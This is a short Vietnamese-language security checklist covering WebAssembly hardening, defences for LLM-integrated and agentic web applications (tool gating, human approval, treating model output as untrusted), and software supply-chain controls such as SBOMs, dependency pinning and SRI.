- [ ] **Bảo mật WebAssembly (`WSTG-WASM-01..06`):** Không nhúng bí mật vào `.wasm`; ưu tiên ngôn ngữ an toàn bộ nhớ (Rust) khi biên dịch Wasm; dùng CSP `'wasm-unsafe-eval'` thay vì `'unsafe-eval'`; tối thiểu hóa `importObject` và quyền thư mục/mạng WASI; không tái sử dụng `WebAssembly.Instance` giữa nhiều tenant mà không xóa sạch linear memory; đặt giới hạn bộ nhớ và Fuel/Epoch CPU.
- [ ] **Bảo mật Ứng dụng Tích hợp LLM / Agentic Web:** Không xem LLM là ranh giới tin cậy; áp đặt cổng kiểm soát công cụ tất định xác minh lược đồ tham số, phân quyền theo danh tính người dùng thực (*User-Delegated Scopes*) và pre-retrieval ACL cho RAG; bắt buộc **Human-in-the-Loop (HITL)** cho hành động nhạy cảm; chặn SSRF trên công cụ mạng; coi đầu ra LLM là dữ liệu không tin cậy (mã hóa ngữ cảnh + CSP `img-src 'self'` chống Markdown image exfiltration).
- [ ] **Bảo mật Chuỗi cung ứng Phần mềm:** Tự động tạo và lưu trữ **SBOM (CycloneDX/SPDX) + VEX** kèm chứng thực nguồn gốc **SLSA** trong CI/CD; ghim toàn bộ phụ thuộc bằng lockfile kiểm tra hàm băm và ghim Commit SHA 40 ký tự cho CI Actions; chống Dependency Confusion bằng namespace riêng; bắt buộc gắn **SRI (`sha384`)** cho mọi tài nguyên script/CSS tải từ CDN ngoài.
